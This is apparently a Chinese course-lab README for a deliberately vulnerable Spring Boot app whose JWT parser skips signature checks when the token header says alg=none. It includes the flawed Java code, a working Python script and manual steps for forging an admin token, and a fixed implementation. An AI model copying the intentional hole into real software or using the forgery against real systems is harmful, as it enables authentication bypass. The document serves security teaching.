# 身份验证失效：JWT 验签绕过（Java · Spring Boot · 自实现 HS256）

> CNS-A《信息安全管理》课程设计 A 题 · 靶场场景 13（`auth-jwt-java-spring`）
> OWASP Top 10:2025 **A07 身份验证失效** · CWE-287（身份验证不当） / CWE-347（未校验密码学签名）
> 技术栈：Java 17 / Spring Boot 3.3.5 / 内嵌 Tomcat（无数据库） · 难度 ★★ · 单容器 768 MB

---

## 一、场景概览

**Lumen 运维控制台** 是一个内部值班与告警演示站点：值班工程师 `ops` 使用公开的演示口令登录后，可以查看值班概览、服务状态和最近告警；控制台还会把浏览器本地保存的 JWT 头部与载荷解码展示出来，方便排查“为什么我的令牌权限不对”。只有角色为 `ADMIN` 的令牌才能打开“管理控制台”读取当前实例的 Flag，而管理员 `admin` 的口令在启动时随机生成后立即丢弃，页面不公布，也无法通过登录接口获得。

问题出在服务端自实现的 JWT 解析器 `JwtService.parse()`：它**完全信任令牌头里的 `alg` 字段**——只要把 `alg` 改成 `none`（大小写不敏感），解析器就跳过 HMAC 验签，直接采信 payload 里的 `sub` / `role` / `uid` 声明。攻击者拿自己的合法 `ops` 令牌，把载荷改成管理员声明、把签名段留空，就能以管理员身份调用 `/api/admin/flag`。

| 项目 | 说明 |
|---|---|
| 应用名 | Lumen 运维控制台（Lumen Ops Console） |
| 端口 | 容器内 `8080`（compose 默认映射宿主 `8080`，可用 `HOST_PORT` 覆盖） |
| 演示账号 | `ops / ops123456`（值班工程师，`role=USER`，`uid=2`）；`admin` 口令随机，页面不公布 |
| 令牌算法 | HS256，密钥来自环境变量 `JWT_SECRET`（有开发默认值），有效期 `JWT_EXPIRATION_MINUTES=480`（8 小时） |
| 漏洞点 | `src/src/main/java/com/cnsrange/jwt/service/JwtService.java`：`parse()` 中 `"none".equalsIgnoreCase(alg)` 分支跳过验签 |
| 授权点 | `controller/AdminController.java`：`GET /api/admin/flag` 直接按令牌声明 `role == "ADMIN"` 放行 |
| 攻击目标 | 伪造 `alg=none` 且 `role=ADMIN` 的令牌 → 调 `/api/admin/flag` 读取 Flag → `POST /verify` 通过校验 |
| 界面风格 | 与场景 1–12 一致的浅色卡片式后台（浅灰底、天空蓝主色 `#0284c7`、无框架原生 JS） |
| 难度 | ★★（medium；会解码/重编码 JWT 即可，不需要爆破密钥） |

### 界面风格

- 浅灰背景 `#f4f6fb` + 白色卡片 + 天空蓝主色 `#0284c7`，与 `cmdi-go-gin` / `idor-java-spring` / `crypto-go-gin` 同一套视觉语言；
- 页面：登录页 `/`、值班控制台 `/console`；
- 前端原生 JS 把所有服务端数据用 `textContent` 写入，不含 `innerHTML` 等 HTML 注入汇点；令牌保存在 `localStorage`（`lumen_token`），每个 `/api/**` 请求带 `Authorization: Bearer …`，401 时清除并回登录页。

![Lumen 运维控制台登录页](docs/evidence/01-lumen-login.png)

---

## 二、交付物清单

```text
auth-jwt-java-spring/
├── Dockerfile                     # 多阶段构建：maven:3.9-eclipse-temurin-17 → eclipse-temurin:17-jre-jammy
├── docker-compose.yml             # 单服务 app，镜像 cns-range/auth-jwt-java-spring:latest
├── docker/entrypoint.sh           # 以 uid 10001 写入 /app/flag（0600）、删除回退文件、unset FLAG、exec java
├── meta.json                      # 场景元数据（appService=app、appPort=8080、memoryLimit=768m、verifyPath=/verify）
├── flag.txt                       # 开发默认 flag（与 compose 默认值一致；生产由调度器注入）
├── .dockerignore / .gitignore
├── src/
│   ├── pom.xml                    # spring-boot-starter-parent 3.3.5；spring-boot-starter-web + spring-security-crypto(仅 BCrypt)
│   └── src/main/
│       ├── resources/
│       │   ├── application.yml    # 端口、优雅停机、flag-file、jwt.secret / expiration-minutes
│       │   ├── pages/             # login.html、console.html（模板由 PageController 输出，no-store）
│       │   └── static/            # style.css、app.js、favicon.svg（经 WebConfig 映射到 /static/**）
│       └── java/com/cnsrange/jwt/
│           ├── AuthJwtApplication.java
│           ├── config/
│           │   ├── SecurityHeadersFilter.java   # CSP / X-Frame-Options / nosniff 等响应头
│           │   ├── WebConfig.java               # /static/** → classpath:/static/
│           │   └── JwtAuthFilter.java           # /api/**（除登录）Bearer 校验，写请求属性
│           ├── controller/
│           │   ├── PageController.java          # /、/console
│           │   ├── AuthController.java          # /api/auth/login、/api/auth/me
│           │   ├── OverviewController.java      # /api/overview（静态示例业务数据）
│           │   ├── AdminController.java         # /api/admin/flag（仅 role=ADMIN）
│           │   ├── VerifyController.java        # /verify（SHA-256 + 恒定时间比较，只返回 passed）
│           │   └── HealthController.java        # /healthz
│           └── service/
│               ├── FlagService.java             # 启动时读取 /app/flag（0600），仅内存持有
│               ├── UserService.java             # 内存账号表：ops 固定口令；admin 随机口令丢弃
│               └── JwtService.java              # ★ 故意漏洞：parse() 对 alg=none 跳过验签
├── scripts/smoke_test.py          # 端到端冒烟测试（仅 Python 标准库；含 alg=none 伪造攻击链）
└── docs/evidence/
    ├── 01-lumen-login.png         # Edge 无头浏览器实际渲染的登录页
    ├── smoke-test-output.txt      # 32/32 全通过（默认 flag）
    ├── custom-flag-smoke-test-output.txt  # 自定义 FLAG 实例 32/32 全通过
    ├── runtime-inspection.txt     # 非 root、/app/flag 权限、进程环境变量无 FLAG、日志无 flag、安全响应头
    └── verification-report.md     # 验证报告（构建、运行、攻击链、边界）
```

> 说明：`.dockerignore` 不打包 `docs/ scripts/ meta.json README.md` 与 `src/target`；场景不依赖数据库、Redis 或任何外部服务。

---

## 三、架构与启动流程

```text
浏览器 / 调度器
      │  HTTP :8080
      ▼
┌────────────────────────── app 容器（uid 10001, 768MB, pids 256, no-new-privileges）──────────────────────────┐
│  Spring Boot 3.3.5 内嵌 Tomcat                                                                              │
│    SecurityHeadersFilter（CSP / X-Frame-Options / nosniff / Referrer-Policy / Permissions-Policy）           │
│    JwtAuthFilter（仅 /api/**，放行 /api/auth/login）：读 Authorization: Bearer → JwtService.parse            │
│      ├─ 通过：request attribute auth.uid / auth.subject / auth.role                                         │
│      └─ 失败：401 {"error":"登录状态无效或已过期，请重新登录。"}                                             │
│    路由：                                                                                                   │
│      GET  /  /console  /static/**  /healthz                                                                │
│      POST /api/auth/login  /verify                                                                          │
│      GET  /api/auth/me  /api/overview  /api/admin/flag（仅 role=ADMIN）                                     │
│                                                                                                             │
│  JwtService                                                                                                 │
│    issue(): HS256 正常签发（sub / role / uid / iat / exp）                                                  │
│    parse(): header.alg == "none"（忽略大小写）→ 直接返回 payload 声明（★ 漏洞）                             │
│             否则仅接受 HS256，MessageDigest.isEqual 比较 HMAC，校验 sub/role/uid/exp                        │
│                                                                                                             │
│  启动时读取 /app/flag（0600，属主 10001）→ 仅保存在内存，只有 role=ADMIN 的请求到 /api/admin/flag 才会返回  │
└─────────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

**启动顺序**：`docker/entrypoint.sh`（uid 10001）→ 读取 `FLAG` 环境变量（为空时回退镜像内 `/app/flag.txt`）→ 写入 `/app/flag`（`0600`）→ 删除 `/app/flag.txt` 并 `unset FLAG` → `exec java ${JAVA_OPTS} -jar /app/app.jar`。应用从 `/app/flag` 读取 Flag，进程环境里没有 `FLAG`，日志中也不出现 Flag 值。

---

## 四、快速开始

```powershell
cd challenges\auth-jwt-java-spring

# 构建并启动（默认宿主端口 8080；本次验证使用 18013）
docker compose -p auth-test up -d --build

# 查看状态与日志
docker ps --filter name=auth-test
docker logs auth-test-app-1

# 浏览器访问
# http://127.0.0.1:8080       （演示账号 ops / ops123456）

# 健康检查
curl.exe -s http://127.0.0.1:8080/healthz
# {"service":"lumen-ops","status":"UP"}

# 一键冒烟测试（含 alg=none 伪造攻击链）
python scripts\smoke_test.py --base-url http://127.0.0.1:8080 --expected-flag "flag{dev_auth_jwt_java_spring_2026}"

# 停止并销毁实例
docker compose -p auth-test down
```

不同宿主端口并行启动：

```powershell
$env:HOST_PORT='18013'; docker compose -p auth-test up -d
```

### 4.1 注入自定义 Flag（调度器等价操作）

```powershell
# PowerShell
$env:FLAG='flag{qa_auth_custom_2026}'; $env:HOST_PORT='18023'
docker compose -p auth-custom up -d
```

```bash
# Bash / Git Bash
FLAG='flag{qa_auth_custom_2026}' HOST_PORT=18023 docker compose -p auth-custom up -d
```

`entrypoint.sh` 会把注入值写入 `/app/flag`，应用的 `/verify` 与管理接口随之使用新值（已实测，见 `docs/evidence/custom-flag-smoke-test-output.txt`）。

### 4.2 调度器对接要点

| 项 | 值 |
|---|---|
| 构建上下文 | 场景目录（`docker-compose.yml` 同级的 `Dockerfile`） |
| 服务名 / 端口 | `app` / `8080` |
| 注入方式 | 环境变量 `FLAG` |
| 可选环境变量 | `JWT_SECRET`（签名密钥，有开发默认值）、`JWT_EXPIRATION_MINUTES`（默认 `480`） |
| 健康检查 | `GET /healthz` 返回 `{"status":"UP","service":"lumen-ops"}`（compose 用 `curl -fsS http://127.0.0.1:8080/healthz`） |
| 通关校验 | `POST /verify`，请求 `{"flag":"..."}`，响应 `{"passed":true|false}` |
| 资源 | `mem_limit: 768m`、`cpus: 1.0`、`pids_limit: 256`、`no-new-privileges`（与 `idor-java-spring` 一致，未设置 `cap_drop`） |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 登录页（静态 HTML，`Cache-Control: no-store`） |
| GET | `/console` | 值班控制台页面壳（不含任何业务数据；无令牌时由前端 JS 跳回 `/`） |
| GET | `/static/app.js` `/static/style.css` `/static/favicon.svg` | 静态资源（`WebConfig` 映射 `classpath:/static/`） |
| POST | `/api/auth/login` | `{"username","password"}` → 200 `{"token":"<jwt>","tokenType":"Bearer","expiresInSeconds":28800,"user":{"uid","username","displayName","role"}}`；口令错误 401；缺字段 400 |
| GET | `/api/auth/me` | 需 `Authorization: Bearer <jwt>` → `{"user":{"uid","username","role"}}`（直接来自令牌声明） |
| GET | `/api/overview` | 需登录 → `{"viewer":{...},"services":[...3 项...],"alerts":[...3 项...]}`（静态示例数据，不含 Flag） |
| GET | `/api/admin/flag` | 需 `role=ADMIN` 的令牌 → `{"flag":"flag{...}"}`；`role=USER` 403 `{"error":"仅管理员可访问管理控制台。"}`；未带/无效令牌 401 |
| GET | `/healthz` | `{"status":"UP","service":"lumen-ops"}` |
| POST | `/verify` | 通关校验，只返回 `{"passed":true|false}`，不回显期望值；非字符串/缺字段/空值/非法 JSON 一律 `passed:false` |

> 所有 `/api/**`（除 `/api/auth/login`）都由 `JwtAuthFilter` 强制读取 `Authorization: Bearer <token>`；缺失、格式错误、签名不符、已过期统一返回 401 与同一条中文提示，不暴露具体解析原因。

### 5.1 正常登录与业务接口示例

```powershell
# 1) ops 登录，拿到合法 JWT
curl.exe -s -X POST http://127.0.0.1:18013/api/auth/login -H "Content-Type: application/json" -d '{\"username\":\"ops\",\"password\":\"ops123456\"}'
# {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJvcHMiLCJyb2xlIjoiVVNFUiIsInVpZCI6MiwiaWF0IjoxNzk4NTU5OTQzLCJleHAiOjE3OTg1ODg3NDN9.<签名>","tokenType":"Bearer","expiresInSeconds":28800,"user":{...}}

# 2) 携带令牌查询身份与概览
curl.exe -s http://127.0.0.1:18013/api/auth/me -H "Authorization: Bearer <TOKEN>"
# {"user":{"uid":2,"username":"ops","role":"USER"}}

# 3) 普通令牌访问管理接口 → 403
curl.exe -s -o NUL -w "%{http_code}" http://127.0.0.1:18013/api/admin/flag -H "Authorization: Bearer <TOKEN>"
# 403
```

### 5.2 `/verify` 示例

```text
POST /verify {"flag":"flag{definitely_wrong}"}        → {"passed":false}
POST /verify {"flag":"flag{dev_auth_jwt_java_spring_2026}"} → {"passed":true}
POST /verify {"flag":12345} / {} / 非法 JSON          → {"passed":false}
```

---

## 六、漏洞说明

### 6.1 漏洞位置与成因

`src/src/main/java/com/cnsrange/jwt/service/JwtService.java`：

```java
// ⚠ 故意保留的漏洞（A07:2025 / CWE-287 / CWE-347）
JsonNode header = objectMapper.readTree(B64_DECODER.decode(parts[0]));
String alg = header.path("alg").asText("");

// alg=none 时跳过签名校验，直接采信 payload 声明
if ("none".equalsIgnoreCase(alg)) {
    return toClaims(objectMapper.readTree(B64_DECODER.decode(parts[1])));
}
if (!"HS256".equals(alg)) {
    throw new InvalidTokenException("unsupported alg");
}
```

以及 `controller/AdminController.java`：

```java
// 授权完全依赖令牌里的 role 声明——声明是否可信取决于 JwtService.parse() 有没有正确验签
if (!"ADMIN".equals(role)) {
    return ResponseEntity.status(403)...body(Map.of("error", "仅管理员可访问管理控制台。"));
}
return ResponseEntity.ok()...body(Map.of("flag", flagService.expectedFlag()));
```

两个问题叠加：

1. **算法由攻击者选择**：JWT 规范（RFC 7519 / JWA）要求校验方固定允许的算法白名单，`none` 只能用于明确声明“不签名”的场景；这里却用令牌头里的 `alg` 决定要不要验签，且大小写不敏感匹配，`none` / `None` / `NONE` 都能通过；
2. **角色声明与身份脱节**：`sub` / `role` / `uid` 全部取自 payload，服务端没有按 `sub` 回查账号表；一旦签名校验被绕过，攻击者可以任意填写管理员声明。

这与历史上 `jsonwebtoken`（CVE-2015-9235）等库的 “alg=none” 绕过属于同一类缺陷：**签名段为空或伪造的令牌被当作合法令牌接受**。

### 6.2 为什么“正常防线”挡不住

应用本身并不是毫无防护：

| 防线 | 实现 | 对 `alg=none` 伪造是否有效 |
|---|---|---|
| HS256 真签名校验（篡改 payload 保留原签名） | `MessageDigest.isEqual(expected, actual)` | **有效**：实测返回 401 |
| 只接受 `HS256` 与 `none` 两种 `alg`，其它算法拒绝 | `!"HS256".equals(alg)` → 抛异常 | 无效：`none` 就在允许分支里 |
| 令牌 8 小时过期、校验 `exp` | `toClaims()` 检查 `exp >= now` | 无效：伪造时保留原 `exp` 即可 |
| `admin` 口令随机生成、不落盘不打印 | `SecureRandom` 24 字节后丢弃 | 无效：攻击者根本不需要口令 |
| 401 统一文案不泄露解析细节、CSP 等安全响应头 | `JwtAuthFilter` / `SecurityHeadersFilter` | 与场景目标无关的加固，不改变验签可绕过 |
| 登录失败不区分“账号不存在/口令错误” | `UserService.authenticate` 统一 `Optional.empty()` | 防口令枚举，但不影响伪造令牌 |

关键认知：**JWT 的安全性完全建立在“服务端严格校验签名且算法由服务端决定”之上**；当解析器允许令牌自己声明“不需要签名”时，后面的过期时间、角色判断、统一错误提示都失去了意义。

### 6.3 攻击链（与 `scripts/smoke_test.py` 一致）

1. 用公开演示账号 `ops / ops123456` 调 `POST /api/auth/login`，得到合法 HS256 令牌 `H.P.S`；
2. Base64URL 解码 `P`，把 payload 改成 `{"sub":"admin","role":"ADMIN","uid":1,"iat":<原值>,"exp":<原值>}`（保留 `exp`，避免过期检查拦截）；
3. 把头部改成 `{"alg":"none","typ":"JWT"}`，重新 Base64URL 编码（无 `=` 填充）；
4. 拼成 `newHeader.newPayload.`（签名段留空；实测 `none` / `None` / `NONE` 均可，第三段填任意值也会被忽略）；
5. 携带 `Authorization: Bearer <伪造令牌>` 请求 `GET /api/admin/flag` → 200 返回 `{"flag":"flag{...}"}`；`GET /api/auth/me` 也会把伪造声明当作真实身份（`{"uid":1,"username":"admin","role":"ADMIN"}`）；
6. 把读到的 Flag 提交 `POST /verify` → `{"passed":true}`。

### 6.4 Flag 的暴露面

- Flag 只存在于 `/app/flag`（`0600`，属主 `uid 10001`）与应用进程内存；
- 进程环境中没有 `FLAG`（entrypoint 已 `unset`）；
- `/healthz`、`/`、`/console`、`/static/**`、`/api/auth/login`、`/api/auth/me`、`/api/overview` 均不返回 Flag；
- 只有通过验签且声明 `role=ADMIN` 的令牌访问 `GET /api/admin/flag` 才返回 Flag。

---

## 七、攻击步骤（已实测）

### 7.1 脚本化通关（仅 Python 标准库）

把下面保存为 `exploit.py`（或直接 `python -` 交互执行），放到任意目录运行：

```python
import base64, json, sys, urllib.request

base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18013"

def b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

def req(method, path, payload=None, token=None):
    data = json.dumps(payload).encode() if payload is not None else None
    headers = {"Content-Type": "application/json"} if data else {}
    if token:
        headers["Authorization"] = "Bearer " + token
    r = urllib.request.Request(base + path, data=data, method=method, headers=headers)
    with urllib.request.urlopen(r, timeout=10) as resp:
        return json.loads(resp.read().decode())

# 1) 用公开演示账号拿合法令牌
login = req("POST", "/api/auth/login", {"username": "ops", "password": "ops123456"})
token = login["token"]
payload = json.loads(base64.urlsafe_b64decode(token.split(".")[1] + "=="))

# 2) 把载荷改成管理员声明，alg 改为 none，签名段留空
payload.update({"sub": "admin", "role": "ADMIN", "uid": 1})
header = b64e(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
body = b64e(json.dumps(payload, separators=(",", ":")).encode())
forged = f"{header}.{body}."

# 3) 访问管理接口拿到 Flag，再提交 /verify
flag = req("GET", "/api/admin/flag", token=forged)["flag"]
print("GET /api/admin/flag =>", flag)
print("/verify =>", req("POST", "/verify", {"flag": flag}))
```

实测输出：

```text
GET /api/admin/flag => flag{dev_auth_jwt_java_spring_2026}
/verify => {'passed': True}
```

### 7.2 浏览器手动通关

1. 打开 `http://127.0.0.1:18013`，用 `ops / ops123456` 登录 → 进入“值班控制台”，右上角显示 `ops · USER`，页面底部“当前会话令牌”会展示 Header / Payload 的 JSON 与原始令牌（`eyJhbGciOiJIUzI1NiIs…`）；此时看不到“管理控制台”卡片；
2. 复制原始令牌，把中间那段（Payload）用任意 Base64URL 工具解码，改成 `"sub":"admin","role":"ADMIN","uid":1`，保留 `iat`/`exp`；
3. 把 Header 改成 `{"alg":"none","typ":"JWT"}`；两段分别 Base64URL 编码（去掉 `=`）后按 `header.payload.` 拼接，**最后那个点后面留空**；
4. 在浏览器开发者工具控制台（或 curl / Burp Repeater）里带 `Authorization: Bearer <伪造令牌>` 请求 `/api/admin/flag`，响应中的 `flag` 字段即本题答案；
5. 把 Flag 提交到平台的 Flag 校验入口（后端转发到实例 `POST /verify`）。

命令行等价写法（PowerShell，先 `$t` 为伪造令牌）：

```powershell
curl.exe -s http://127.0.0.1:18013/api/admin/flag -H "Authorization: Bearer $t"
# {"flag":"flag{dev_auth_jwt_java_spring_2026}"}
```

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18013 --expected-flag "flag{dev_auth_jwt_java_spring_2026}"
```

覆盖 32 项检查：健康检查、登录页/控制台页与静态资源约束（无题面/Hint/Flag、`app.js` 仅 `textContent` 无 HTML 注入汇点）、未携带/畸形令牌访问 `/api/**` 统一 401、错误口令与缺字段登录被拒、`admin` 随机口令无法登录、`ops` 登录签发 HS256 令牌、`/api/auth/me`、`/api/overview`、`ops` 访问管理接口 403、**篡改 payload 保留原签名被 401**、**alg=none / None / NONE 三种伪造令牌均 200 返回 Flag**、伪造令牌被 `/api/auth/me` 采信为 `admin/ADMIN/uid=1`、`/verify` 负例与正例（读到 Flag 与期望注入值一致）、Flag 文件与 `application.yml` 不可经 HTTP 读取。实测结果 `32/32 checks passed, 0 failed`（`docs/evidence/smoke-test-output.txt`）。

---

## 八、修复对照

### 8.1 安全校验实现（文档对照，不应用到当前漏洞版）

```java
// 修复方式：算法由服务端固定白名单决定（不接受令牌头自报 alg）；只接受 HS256 并用恒定时间比较；
// 密钥长度 ≥ 32 字节且来自环境变量/密钥管理服务；角色从服务端账号表按 sub 回查。
private static final String EXPECTED_ALG = "HS256";
private static final long MAX_TOKEN_LENGTH = 4096;

public TokenClaims parseFixed(String token) {
    if (token == null || token.length() > MAX_TOKEN_LENGTH) {
        throw new InvalidTokenException("bad token");
    }
    String[] parts = token.split("\\.", -1);
    if (parts.length != 3 || parts[2].isEmpty()) {
        throw new InvalidTokenException("malformed token");
    }
    byte[] signature;
    JsonNode header;
    JsonNode payload;
    try {
        header = objectMapper.readTree(Base64.getUrlDecoder().decode(parts[0]));
        payload = objectMapper.readTree(Base64.getUrlDecoder().decode(parts[1]));
        signature = Base64.getUrlDecoder().decode(parts[2]);
    } catch (Exception ex) {
        throw new InvalidTokenException("unreadable token");
    }
    // 1) 算法必须与预期完全一致；绝不接受 none，也不信任 header.alg 来“选择”验证方式
    if (!EXPECTED_ALG.equals(header.path("alg").asText(""))) {
        throw new InvalidTokenException("unexpected alg");
    }
    // 2) 校验签名（HMAC-SHA256，恒定时间比较）
    byte[] expected = hmacSha256(parts[0] + "." + parts[1]);
    if (!MessageDigest.isEqual(expected, signature)) {
        throw new InvalidTokenException("bad signature");
    }
    // 3) 校验 iss / aud / exp / nbf（此处略），并检查 sub 是否仍是有效账号
    TokenClaims claims = toClaims(payload);
    Account account = userService.findByUsername(claims.subject())
            .orElseThrow(() -> new InvalidTokenException("unknown subject"));
    return new TokenClaims(account.username(), account.role(), account.uid(), claims.exp()); // 角色以服务端为准
}
```

配套要求：

- 不要自己手写 JWT 解析；优先使用维护中的库（如 Nimbus JOSE+JWT、jjwt、Spring Security OAuth2 Resource Server），并显式固定允许的算法；
- 密钥通过环境变量/密钥管理服务注入，长度 ≥ 256 bit，禁止使用仓库里的开发默认值上线；支持轮换（`kid`）；
- 授权以服务端账号/权限数据为准，不要把 `role` 当作事实；管理接口同时做服务端权限查询与审计日志；
- 令牌失效（改密、登出、风控）用短有效期 + 刷新令牌或服务端黑名单（`jti`）；
- 对 401/403 记录审计日志并监控异常模式（同一账号突然出现 `ADMIN` 角色、同一 IP 大量 401）。

### 8.2 修复后的回归验证建议

| 用例 | 期望 |
|---|---|
| `alg=none` / `None` / `NONE` 伪造令牌访问 `/api/admin/flag` | 401 |
| 篡改 payload 保留原签名 | 401 |
| 签名段为空或长度为 0 | 401 |
| 用 `ops` 合法令牌访问 `/api/admin/flag` | 403 |
| 伪造令牌中把 `role` 改为随意值（如 `SUPERADMIN`） | 服务端按账号表回查角色，仍为 `USER` → 403 |
| 过期令牌 | 401 |
| 正常 `ops` 登录后访问 `/api/overview` | 200 |

---

## 九、验证记录

| 验证项 | 结果 | 证据 |
|---|---|---|
| 镜像构建（`docker build -t cns-range/auth-jwt-java-spring:latest .`） | 成功（`maven:3.9-eclipse-temurin-17` 打包 → `eclipse-temurin:17-jre-jammy`） | 本次构建日志 |
| 容器启动 / 健康检查 | `GET /healthz` → `{"service":"lumen-ops","status":"UP"}`，compose healthcheck 通过 | `docs/evidence/smoke-test-output.txt` |
| 端到端冒烟测试（默认 Flag） | **32/32 通过**，`exit=0` | `docs/evidence/smoke-test-output.txt` |
| 默认 Flag 攻击链 | 用 `ops` 令牌伪造 `alg=none` + `role=ADMIN` → `GET /api/admin/flag` 返回 `flag{dev_auth_jwt_java_spring_2026}` → `/verify passed=true` | 同上 |
| 自定义 Flag（`flag{qa_auth_custom_2026}`，`HOST_PORT=18023`） | **32/32 通过**，读到并校验通过自定义 Flag | `docs/evidence/custom-flag-smoke-test-output.txt` |
| 运行身份与权限 | `uid=10001(range)`；`/app/flag` 为 `-rw------- 10001:10001`（35 字节）；进程环境无 `FLAG`；`User=10001:10001`、`Memory=805306368`、`PidsLimit=256`、`SecurityOpt=[no-new-privileges:true]` | `docs/evidence/runtime-inspection.txt` |
| 日志保密 | 容器日志中出现 `flag{` 的次数为 0 | `docs/evidence/runtime-inspection.txt` |
| 安全响应头 | `/` 返回 `X-Content-Type-Options: nosniff`、`X-Frame-Options: DENY`、`Referrer-Policy: no-referrer`、`CSP`（`script-src 'self'`）、`Cache-Control: no-store` | `docs/evidence/runtime-inspection.txt` |

---

## 十、边界说明与注意事项

1. **仅限隔离教学环境**：本应用故意保留 `alg=none` 验签绕过漏洞，禁止部署到公网或任何真实业务环境；实例使用 `no-new-privileges`、非 root（uid 10001）、768 MB 内存与 256 进程上限，仅本机回环/调度器内网可达。
2. **不做与本场景无关的加固**：没有引入 HTTPS/HSTS、刷新令牌、登录限频与账号锁定（避免把目标漏洞淹没在无关防护里）；`/verify` 与管理员接口仍做了恒定时间比较与不回显期望值。
3. **`JWT_SECRET` 有开发默认值**：生产调度器可注入独立密钥，但本场景的漏洞与密钥强度无关——攻击链不需要知道密钥。
4. **无状态、可重复测试**：账号表与 Flag 都在内存中，冒烟测试不修改任何持久化状态；`docker compose -p auth-test down && up -d` 即可得到干净实例。
5. **实现细节备注**：本场景的 `/api/admin/flag` 仅判断 `role == "ADMIN"`，不要求 `uid` 或 `sub` 与账号表匹配（这正是“信任令牌声明”的体现）；`JwtAuthFilter` 对所有 `/api/**`（除 `/api/auth/login`）生效，`/verify`、`/healthz` 与静态资源不走 JWT 校验。
6. **`role` 大小写**：合法签发时 `admin` 的 `role` 为 `ADMIN`、`ops` 为 `USER`；伪造时 payload 里的 `role` 必须为大写 `ADMIN`（大小写敏感比较）。
